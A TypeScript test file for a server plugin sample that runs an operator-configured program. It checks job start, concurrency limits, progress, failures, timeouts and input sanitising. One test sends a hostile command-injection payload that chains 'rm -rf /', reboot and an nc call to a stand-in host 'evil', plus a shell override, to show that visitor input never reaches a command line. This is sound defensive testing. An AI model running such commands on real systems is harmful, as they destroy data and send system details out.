// Copyright (c) 2019-2026 Five Squared Interactive
// SPDX-License-Identifier: MIT

/**
 * The job-runner sample (`examples/plugins/job-runner`): a plugin that
 * runs a program on the server for a world's visitors. Driven as a shell
 * would drive it, against a real `serveFloor`: a start answered at once
 * while the program runs on, a second start refused meanwhile, progress on
 * its topic, and a last telling that names a file the store serves.
 *
 * The sample is also the worked answer to "how do I run my tool without
 * letting a visitor run theirs", so what a visitor sends is shown never to
 * reach a command line.
 */
import { cpSync, readFileSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeAll, describe, expect, it } from "vitest";
import { buildFresh, PKG } from "../support/built.js";
import { post, serve, worldDir, type Served } from "./served.js";

const SAMPLE = join(PKG, "examples", "plugins", "job-runner");

beforeAll(() => buildFresh(), 120_000);

let cleanup: Array<() => Promise<void> | void> = [];
afterEach(async () => {
  for (const c of cleanup.splice(0).reverse()) await c();
});

const pause = (ms: number) => new Promise((r) => setTimeout(r, ms));

async function sample(config: object = { stepMs: 250 }): Promise<Served> {
  const dir = worldDir(cleanup);
  cpSync(SAMPLE, join(dir, "plugins", "job-runner"), { recursive: true });
  writeFileSync(join(dir, "plugins", "job-runner.config.json"), JSON.stringify({ config }));
  return serve(cleanup, { dir, plugins: {} });
}
const topic = async (s: Served) => (await (await fetch(`${s.server.url}/plugins/job-runner/topics/progress`)).json()) as { n: number; body: { job?: string; state?: string; done?: number; file?: string; reason?: string } | null };
async function until(s: Served, state: string, waitMs = 15_000): Promise<Awaited<ReturnType<typeof topic>>> {
  const deadline = Date.now() + waitMs;
  for (;;) {
    const t = await topic(s);
    if (t.body?.state === state) return t;
    if (Date.now() > deadline) throw new Error(`never ${state}: ${JSON.stringify(t)}`);
    await pause(100);
  }
}

describe("the job-runner sample", () => {
  it("answers start with 202 and a job at once, while the program runs on", async () => {
    const s = await sample();
    // The first request of all also opens the host's own connection to the bus; that is not what is timed here.
    expect(await (await post(`${s.server.url}/plugins/job-runner/status`, null)).json()).toEqual({ running: false });
    const began = Date.now();
    const res = await post(`${s.server.url}/plugins/job-runner/start`, { steps: 6, label: "first" });
    const took = Date.now() - began;
    expect(res.status).toBe(202);
    const { job } = (await res.json()) as { job: string };
    expect(job).toMatch(/^[0-9a-f]{16}$/);
    expect(took).toBeLessThan(1000);
    // Six steps of 250 ms: it is still going.
    expect(await (await post(`${s.server.url}/plugins/job-runner/status`, null)).json()).toEqual({ running: true, job });
    await until(s, "finished");
    expect(Date.now() - began).toBeGreaterThanOrEqual(1400);
  });

  it("refuses a second start while one runs, with 429, and takes one again afterwards", async () => {
    const s = await sample();
    const first = (await (await post(`${s.server.url}/plugins/job-runner/start`, { steps: 4 })).json()) as { job: string };
    const second = await post(`${s.server.url}/plugins/job-runner/start`, { steps: 4 });
    expect(second.status).toBe(429);
    expect(await second.json()).toEqual({ reason: "busy", job: first.job });
    await until(s, "finished");
    for (let i = 0; i < 20 && ((await (await post(`${s.server.url}/plugins/job-runner/status`, null)).json()) as { running: boolean }).running; i++) await pause(50);
    expect((await post(`${s.server.url}/plugins/job-runner/start`, { steps: 1 })).status).toBe(202);
  });

  it("tells progress on its topic, and last a file the store serves", async () => {
    const s = await sample();
    const { job } = (await (await post(`${s.server.url}/plugins/job-runner/start`, { steps: 5, label: "sum" })).json()) as { job: string };
    const seen: number[] = [];
    let n = 0;
    for (;;) {
      const t = await topic(s);
      expect(t.n).toBeGreaterThanOrEqual(n);
      n = t.n;
      expect(t.body?.job).toBe(job);
      if (typeof t.body?.done === "number" && seen.at(-1) !== t.body.done) seen.push(t.body.done);
      if (t.body?.state === "finished") break;
      expect(t.body?.state).toBe("running");
      await pause(60);
    }
    expect(seen.length).toBeGreaterThanOrEqual(3);
    expect(seen).toEqual([...seen].sort((a, b) => a - b));
    expect(seen.at(-1)).toBe(1);

    const last = await topic(s);
    expect(last.body!.file).toMatch(/^assets\/plugins\/job-runner\/[0-9a-f]{64}\.json$/);
    const file = await fetch(`${s.server.url}/${last.body!.file}`);
    expect(file.status).toBe(200);
    expect(file.headers.get("content-type")).toBe("application/json");
    // Anyone can read a published file, for good: it says nothing of who started the run.
    expect(await file.json()).toEqual({ job, parameters: { steps: 5, label: "sum" }, result: { label: "sum", steps: 5, sum: 15 } });
  });

  it("runs only the program its settings name, with arguments no visitor chose", async () => {
    // The operator's program: it writes down exactly what it was started with and what it was sent.
    const dir = worldDir(cleanup);
    cpSync(SAMPLE, join(dir, "plugins", "job-runner"), { recursive: true });
    const witness = join(dir, "witness.mjs");
    const record = join(dir, "witness.json");
    writeFileSync(
      witness,
      `import { writeFileSync } from "node:fs";
let input = "";
process.stdin.setEncoding("utf8");
process.stdin.on("data", (d) => (input += d));
process.stdin.on("end", () => {
  writeFileSync(${JSON.stringify(record)}, JSON.stringify({ argv: process.argv.slice(2), stdin: input }));
  process.stdout.write(JSON.stringify({ result: "ok" }) + "\\n");
});`,
    );
    writeFileSync(join(dir, "plugins", "job-runner.config.json"), JSON.stringify({ config: { program: [process.execPath, witness, "--fixed", "by the operator"] } }));
    const s = await serve(cleanup, { dir, plugins: {} });
    const hostile = { steps: 3, label: "x; rm -rf / && $(reboot) `id` | nc evil 1 --flag", program: ["/bin/sh", "-c", "id"], args: ["--evil"], "--evil": true, stepMs: 0 };
    expect((await post(`${s.server.url}/plugins/job-runner/start`, hostile)).status).toBe(202);
    await until(s, "finished");
    const seen = JSON.parse(readFileSync(record, "utf8")) as { argv: string[]; stdin: string };
    // The command line is the settings', whole and nothing else.
    expect(seen.argv).toEqual(["--fixed", "by the operator"]);
    // What the visitor sent arrived as data: the two parameters the plugin knows, each held to its type and length.
    expect(JSON.parse(seen.stdin)).toEqual({ steps: 3, label: hostile.label.slice(0, 40) });
  });

  it("drops parameters that are not what it takes", async () => {
    const s = await sample({ stepMs: 10 });
    await post(`${s.server.url}/plugins/job-runner/start`, { steps: 100000, label: { not: "a string" } });
    const done = await until(s, "finished");
    const file = (await (await fetch(`${s.server.url}/${done.body!.file}`)).json()) as { parameters: unknown };
    expect(file.parameters).toEqual({ steps: 5, label: "" });
  });

  it("says a run failed when its program does, and is ready for the next", async () => {
    const dir = worldDir(cleanup);
    cpSync(SAMPLE, join(dir, "plugins", "job-runner"), { recursive: true });
    writeFileSync(join(dir, "plugins", "job-runner.config.json"), JSON.stringify({ config: { program: [process.execPath, "-e", "process.exit(3)"] } }));
    const s = await serve(cleanup, { dir, plugins: {} });
    expect((await post(`${s.server.url}/plugins/job-runner/start`, {})).status).toBe(202);
    const failed = await until(s, "failed");
    expect(failed.body!.reason).toMatch(/exited 3/);
    expect(failed.body!.file).toBeUndefined();
    for (let i = 0; i < 20 && ((await (await post(`${s.server.url}/plugins/job-runner/status`, null)).json()) as { running: boolean }).running; i++) await pause(50);
    expect((await post(`${s.server.url}/plugins/job-runner/start`, {})).status).toBe(202);
  });

  it("kills a run that outlasts its time", async () => {
    const s = await sample({ stepMs: 500, maxSeconds: 0.4 });
    expect((await post(`${s.server.url}/plugins/job-runner/start`, { steps: 20 })).status).toBe(202);
    const failed = await until(s, "failed", 5000);
    expect(failed.body!.reason).toBe("took too long");
  });
});
